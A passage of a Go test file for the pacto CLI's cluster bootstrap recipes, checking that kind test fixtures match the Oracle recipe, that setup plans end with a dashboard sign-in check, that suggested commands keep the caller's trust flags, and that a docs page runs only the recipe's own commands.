// holds marker.
func heredoc(t *testing.T, p recipe.Plan, marker string) string {
	t.Helper()
	for _, s := range p.Steps {
		if strings.Contains(s.Command, marker) {
			_, body, _ := strings.Cut(s.Command, "<<'EOF'\n")
			body, _, _ = strings.Cut(body, "\nEOF")
			return body + "\n"
		}
	}
	t.Fatalf("no step holds %q", marker)
	return ""
}

// TestKindPublicIngressMatchesOracleRecipe: the kind leg solo-public-tls
// applies the oracle recipe's own redirect, issuer and Traefik values, so
// the two cannot drift. The issuer differs only in its directory (pebble)
// and in skipping pebble's test certificate.
func TestKindPublicIngressMatchesOracleRecipe(t *testing.T) {
	p := oraclePlan(t, map[string]string{"acmeServer": "https://pebble.pebble.svc:14000/dir"})
	mw := heredoc(t, p, "kind: Middleware")
	redirect, chartCfg, ok := strings.Cut(mw, "---\n")
	if !ok {
		t.Fatal("the Traefik step holds no HelmChartConfig after its Middleware")
	}
	_, values, _ := strings.Cut(chartCfg, "valuesContent: |-\n")
	lines := strings.Split(strings.TrimRight(values, "\n"), "\n")
	indent := lines[0][:len(lines[0])-len(strings.TrimLeft(lines[0], " "))]
	var dedent []string
	for _, l := range lines {
		dedent = append(dedent, strings.TrimPrefix(l, indent))
	}
	issuer := heredoc(t, p, "kind: ClusterIssuer")
	read := func(name string) string {
		b, err := os.ReadFile(filepath.Join("..", "..", "tests", "acceptance", "kind", "testdata", name))
		if err != nil {
			t.Fatal(err)
		}
		return string(b)
	}
	kindIssuer := strings.Replace(read("public-ingress.yaml"), "    skipTLSVerify: true\n", "", 1)
	if want := redirect + "---\n" + issuer; kindIssuer != want {
		t.Errorf("tests/acceptance/kind/testdata/public-ingress.yaml drifted from the recipe:\n%s\nwant\n%s", kindIssuer, want)
	}
	if got, want := read("traefik-values.yaml"), strings.Join(dedent, "\n")+"\n"; got != want {
		t.Errorf("tests/acceptance/kind/testdata/traefik-values.yaml drifted from the recipe's HelmChartConfig:\n%s\nwant\n%s", got, want)
	}
}

// TestEverySetupEndsWithSignIn (cold test W14 blocker): on every target of
// the starter recipe, the plan ends with the setup check, which parses as
// bash, prints a dashboard sign-in link and names pacto dashboard for
// acting as yourself; the plan and --apply's end render it in place of a
// bare readiness claim name.
func TestEverySetupEndsWithSignIn(t *testing.T) {
	b := pactoK3s(t)
	for _, target := range []string{"oracle", "hetzner", "generic", "aws", "gcp", "azure"} {
		p := k3sDefaultPlan(t, b, target)
		for _, want := range []string{"create token pacto-viewer --audience pacto-dashboard --duration 10m", "/#token=", "pacto dashboard"} {
			if !strings.Contains(p.Check, want) {
				t.Errorf("%s: the setup check misses %q:\n%s", target, want, p.Check)
			}
		}
		if strings.Contains(p.Check, "${") || strings.Contains(p.Check, "<domain>") || strings.Contains(p.Check, "<region>") {
			t.Errorf("%s: the setup check holds a placeholder:\n%s", target, p.Check)
		}
		if out, err := exec.CommandContext(t.Context(), "bash", "-n", "-c", p.Check).CombinedOutput(); err != nil {
			t.Errorf("%s: the setup check is no bash: %v\n%s", target, err, out)
		}
		var out bytes.Buffer
		p.Render(&out)
		if !strings.Contains(out.String(), "Once every step is done, check the setup and sign in:") || strings.Contains(out.String(), "Readiness claims checked") {
			t.Errorf("%s: the plan does not end with the check:\n%s", target, out.String())
		}
	}
}

// k3sDefaultPlan plans target with the sample inputs its steps read, the
// oracle target on its default path (no domain).
func k3sDefaultPlan(t *testing.T, b block.Block, target string) recipe.Plan {
	t.Helper()
	doc, err := block.Setup(b, target)
	if err != nil {
		t.Fatal(err)
	}
	given := map[string]string{}
	for name, v := range k3sInputs {
		if strings.Contains(doc.Steps, "${"+name+"}") && (target != "oracle" || name != "domain") {
			given[name] = v
		}
	}
	p, err := recipe.Parse(doc, b.Files["configuration/extensions.schema.json"], given)
	if err != nil {
		t.Fatalf("%s: %v", target, err)
	}
	return p
}

// TestBootstrapSuggestionsCarryTheCallersFlags (cold test W14): every pacto
// bootstrap command the CLI prints for the person to run next, on every
// path (the listing, a written plan, an edited plan, a run with no terminal,
// a failed step), carries the --recipe and trust flags the person passed,
// so copying it never repeats the refusal they already got past. A plan
// file names its recipe, so a suggested --apply carries no --recipe.
func TestBootstrapSuggestionsCarryTheCallersFlags(t *testing.T) {
	const ref, key = "reg.io/acme/adapters/recipe:1.0.0@sha256:abc", "/keys/my key.pem"
	trust := " --trust-key '" + key + "' --trusted-root root.json"
	flags := []string{"--trust-key", key, "--trusted-root", "root.json"}
	check := func(name, text string) {
		t.Helper()
		found := regexp.MustCompile(`pacto bootstrap [^\n]*`).FindAllString(text, -1)
		if len(found) == 0 {
			t.Errorf("%s: no suggested command in\n%s", name, text)
		}
		for _, c := range found {
			want := " --recipe " + ref + trust
			if strings.Contains(c, " --apply ") {
				want = trust
			}
			if !strings.Contains(c, want) || (want == trust && strings.Contains(c, "--recipe")) {
				t.Errorf("%s: %q does not carry %q", name, c, want)
			}
		}
	}
	errText := func(err error) string {
		if r, ok := refusal.As(err); ok {
			return r.Message + "\n" + r.CLI
		}
		return fmt.Sprint(err)
	}

	d := (&bootstrapEnv{}).deps()
	d.bootstrapRecipe = func(*app.Service, context.Context, string) (block.Block, error) { return pactoK3s(t), nil }
	root := newRootCommand(app.NewService(nil, nil), VersionInfo{Version: "dev"}, d)
	var out bytes.Buffer
	root.SetOut(&out)
	if err := Execute(context.Background(), root, append([]string{"bootstrap", "--recipe", ref}, flags...)); err != nil {
		t.Fatal(err)
	}
	check("listing", out.String())

	e := &bootstrapEnv{fail: "step3"}
	path := filepath.Join(t.TempDir(), "plan.json")
	o, err := e.bootstrap(t, strings.NewReader(""), append([]string{"generic", "--recipe", ref, "--input", "region=eu-2", "--plan", path}, flags...)...)
	if err != nil {
		t.Fatal(err)
	}
	check("plan", o[strings.Index(o, "plan written"):])
	_, err = e.bootstrap(t, strings.NewReader(""), append([]string{"--apply", path}, flags...)...)
	check("no terminal", errText(err))
	_, err = e.bootstrap(t, tty("y\n"), append([]string{"--apply", path}, flags...)...)
	check("failed step", errText(err))
	_, err = e.bootstrap(t, strings.NewReader(""), append([]string{"--plan", path, "--recipe", ref}, flags...)...)
	check("no target", errText(err))
	raw, _ := os.ReadFile(path)
	if err := os.WriteFile(path, bytes.Replace(raw, []byte("step4"), []byte("step5"), 1), 0o600); err != nil {
		t.Fatal(err)
	}
	_, err = e.bootstrap(t, tty("y\n"), append([]string{"--apply", path}, flags...)...)
	check("edited plan", errText(err))
}

// TestBootstrapSuggestsOnlyThroughOneRule: every "pacto bootstrap ..."
// string bootstrap.go builds outside the help text is an argument of
// bootstrapArgs.suggest, so a suggestion added later carries the caller's
// flags too.
func TestBootstrapSuggestsOnlyThroughOneRule(t *testing.T) {
	src, err := os.ReadFile("bootstrap.go")
	if err != nil {
		t.Fatal(err)
	}
	code := string(src)
	start, end := strings.Index(code, "Long: `"), strings.Index(code, "Args: cobra.MaximumNArgs")
	code = code[:start] + code[end:]
	for _, line := range strings.Split(code, "\n") {
		l := strings.TrimSpace(line)
		if strings.HasPrefix(l, "//") || !strings.Contains(l, `"pacto bootstrap `) || strings.HasPrefix(l, "if !strings.HasPrefix(cmd") {
			continue
		}
		if !regexp.MustCompile(`suggest\("pacto bootstrap `).MatchString(l) {
			t.Errorf("a suggested command built outside suggest: %s", l)
		}
	}
}

// TestSmallTeamDocsRunTheRecipesCommands (cold test W14): each oci or
// pacto bootstrap line the small-team page tells a person to run is a
// command the oracle recipe runs, or the door's command for oracle,
// placeholders aside, so the page never asks for a profile, flag or input
// the recipe does not read (the docs' oci session authenticate once left
// out the recipe's --profile-name DEFAULT).
func TestSmallTeamDocsRunTheRecipesCommands(t *testing.T) {
	page, err := os.ReadFile("../../docs/run-alone-or-small-team.md")
	if err != nil {
		t.Fatal(err)
	}
	ph := regexp.MustCompile(`\$\{[A-Za-z_][A-Za-z0-9_]*\}|<[^>]+>`)
	norm := func(s string) string { return ph.ReplaceAllString(strings.TrimSpace(s), "<>") }
	b := pactoK3s(t)
	doc, err := block.Setup(b, "oracle")
	if err != nil {
		t.Fatal(err)
	}
	known := map[string]bool{}
	for l := range strings.SplitSeq(doc.Steps, "\n") {
		known[norm(l)] = true
	}
	for _, d := range door.Recommend(door.FreeCloud, 0, door.Currency, []block.Block{b}, time.Now()) {
		known[norm(d.Primary)] = true
	}
	n := 0
	for l := range strings.SplitSeq(string(page), "\n") {
		if strings.HasPrefix(l, "oci ") || strings.HasPrefix(l, "pacto bootstrap oracle") {
			n++
			if !known[norm(l)] {
				t.Errorf("the page runs %q, which the oracle recipe and its door never run", l)
			}
		}
	}
	if n < 2 {
		t.Fatalf("the page runs %d oci or pacto bootstrap oracle lines; the test reads none", n)
	}
}
